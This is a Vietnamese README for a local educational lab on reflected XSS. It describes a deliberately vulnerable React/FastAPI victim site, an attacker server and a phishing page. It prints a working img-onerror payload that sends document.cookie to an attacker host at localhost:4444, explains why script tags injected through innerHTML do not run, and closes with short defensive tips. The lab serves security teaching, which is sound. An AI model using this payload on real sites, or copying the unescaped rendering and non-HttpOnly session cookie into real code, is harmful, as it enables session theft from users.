# XSS Lab Pro — Reflected XSS & đánh cắp cookie (demo giáo dục)

Lab mô phỏng **hai origin độc lập**: trang nạn nhân (React + FastAPI) và máy chủ kẻ tấn công (FastAPI), chạy local để quan sát luồng **Reflected XSS** qua tham số URL và gửi cookie về server attacker.

**Chỉ dùng trong môi trường học tập / máy cá nhân. Không triển khai hoặc nhắm vào hệ thống thật.**

---

## Kiến trúc & cổng

| Thành phần | Công nghệ | Cổng | Vai trò |
|------------|-----------|------|---------|
| Victim — frontend | React (CRA) | **3010** | UI tìm kiếm môn học; đọc `?subject=` từ URL; render `msg` từ API bằng `dangerouslySetInnerHTML`. |
| Victim — backend | FastAPI + SQLite | **8000** | `GET /login` set cookie `session_id` (cố tình **không** `HttpOnly`); `GET /api/search?subject=` trả JSON có `msg` chứa `subject` thô. |
| Attacker | FastAPI | **4444** | `GET /log?c=` nhận chuỗi cookie, append vào `attacker-site/server/hacked_logs.txt`. |

Trang mồi tĩnh: `phishing/index.html` (mở bằng trình duyệt hoặc `python -m http.server` nếu cần).

---

## Luồng demo (đối chiếu code)

1. **Khởi động** cả victim backend (8000), victim frontend (3010), attacker (4444). Có thể dùng `./run-lab.sh` (xem mục dưới).
2. **Nạn nhân** mở `http://localhost:3010`, bấm **Đăng nhập** → frontend gọi `http://localhost:8000/login` với `credentials: "include"` → backend set cookie `session_id` (đọc được bằng `document.cookie` trong lab).
3. **Xác minh cookie (tùy chọn):** DevTools → Application → Cookies → `http://localhost:8000` (cookie được set từ response API; origin trang là `localhost:3010` nhưng cookie thuộc backend theo cấu hình `Set-Cookie`).
4. **Kẻ tấn công** gửi link có payload trong query `subject`. Khi nạn nhân mở link:
   - `App.js` đọc `subject` từ `window.location.search` (`useEffect`).
   - Gọi `GET /api/search?subject=...` (đã `encodeURIComponent` khi fetch).
   - Backend nhúng `subject` vào chuỗi `msg`.
   - React gán `msg` vào DOM qua `dangerouslySetInnerHTML` → payload HTML/JS được chèn vào trang.
5. **Payload** thực hiện `fetch` tới `http://localhost:4444/log?c=` + `document.cookie` → attacker ghi dòng mới vào `attacker-site/server/hacked_logs.txt`.

### Vì sao link `?subject=<script>...</script>` không tạo log?

Luồng vẫn đúng (API trả `msg`, React gán vào `dangerouslySetInnerHTML`), nhưng **HTML5 quy định**: nội dung chèn qua `innerHTML` **không được thực thi** như script — thẻ `<script>` chỉ parse, **không chạy**. Vì vậy `fetch(...)` **không bao giờ gọi**, attacker không nhận request.

**Payload lab nên dùng** (handler sự kiện, vẫn phản xạ qua `msg`):

```text
<img src=x onerror="fetch('http://localhost:4444/log?c='+encodeURIComponent(document.cookie))">
```

Toàn bộ giá trị `subject` cần **URL-encode** trong link. Trang `phishing/index.html` có sẵn link mẫu đã encode.

**Cookie `session_id`:** Backend dùng `SameSite=lax` để Chrome chấp nhận cookie trên `http://localhost` (tránh từ chối cặp `SameSite=None` + `Secure=false`). Sau **Đăng nhập**, kiểm tra `document.cookie` trên trang 3010 trước khi thử payload.

---

## Cấu trúc thư mục

```text
xss-lab-pro/
├── requirements.txt
├── run-lab.sh
├── README.md
├── victim-site/
│   ├── backend/
│   │   └── main.py          # API + SQLite students.db
│   └── frontend/
│       ├── .env             # PORT=3010
│       ├── package.json
│       └── src/App.js       # Reflected XSS qua msg + URL subject
├── attacker-site/server/
│   ├── main.py              # uvicorn: app từ attacker_server
│   ├── attacker_server.py   # GET /log
│   └── hacked_logs.txt      # log cookie (tạo/ghi khi có request)
└── phishing/
    └── index.html           # ví dụ link / payload
```

---

## Yêu cầu

- Python 3, `pip`
- Node.js + `npm`
- `uvicorn` (cài qua `requirements.txt` hoặc `pip install uvicorn`)

---

## Cài đặt

```bash
cd xss-lab-pro

# Python (khuyến nghị dùng venv)
python3 -m venv venv
source venv/bin/activate   # Windows: venv\Scripts\activate
pip install -r requirements.txt

# Frontend victim (lần đầu)
cd victim-site/frontend
npm install
cd ../..
```

---

## Chạy lab

### Một lệnh (cả 3 tiến trình)

```bash
chmod +x run-lab.sh
./run-lab.sh
```

Script chạy song song: victim API `:8000`, attacker `:4444`, React dev server `:3010`. **Ctrl+C** để dừng tất cả.

### Chạy thủ công (3 terminal)

```bash
# Terminal 1 — victim API
cd victim-site/backend && uvicorn main:app --host 0.0.0.0 --port 8000

# Terminal 2 — attacker
cd attacker-site/server && uvicorn main:app --host 0.0.0.0 --port 4444

# Terminal 3 — victim UI (PORT có trong .env; có thể export thêm)
cd victim-site/frontend && npm start
```

Sau đó mở: `http://localhost:3010`.

---

## Payload & kiểm tra kết quả

- **Không dùng** payload `<script>...</script>` trong `subject` — sẽ **không có log** (xem mục “Vì sao link… không tạo log?” phía trên).
- Mở `phishing/index.html` trong trình duyệt và bấm link **“Mo victim + payload img”**, hoặc dùng URL đã encode (payload `img onerror`) tương tự trong file đó.

- Sau khi nạn nhân đã **Đăng nhập** và mở link payload, mở file:

  `attacker-site/server/hacked_logs.txt`

  để xem dòng log có chứa `session_id=...`.

---

## Tài liệu tham chiếu trong repo

| File | Điểm chính |
|------|------------|
| `victim-site/backend/main.py` | `set_cookie(..., httponly` mặc định False); `msg` phản xạ `subject`. |
| `victim-site/frontend/src/App.js` | Đọc `subject` từ URL; `dangerouslySetInnerHTML` trên `msg`. |
| `attacker-site/server/attacker_server.py` | `GET /log?c=` → append `hacked_logs.txt`. |

---

## Cookie & SameSite (localhost)

Backend dùng `samesite="lax"` + `secure=False` cho lab trên `http://localhost`. Nếu vẫn không thấy `session_id` trong Application → Cookies, thử đăng nhập lại sau khi xóa cookie cũ cho `localhost`.

---

## Phòng thủ (nhắc nhanh)

- Không phản xạ / không render HTML thô từ input; escape hoặc dùng framework an toàn mặc định.
- Cookie phiên: `HttpOnly`, `Secure`, `SameSite` phù hợp.
- CSP, sanitize đầu ra, validate input phía server.
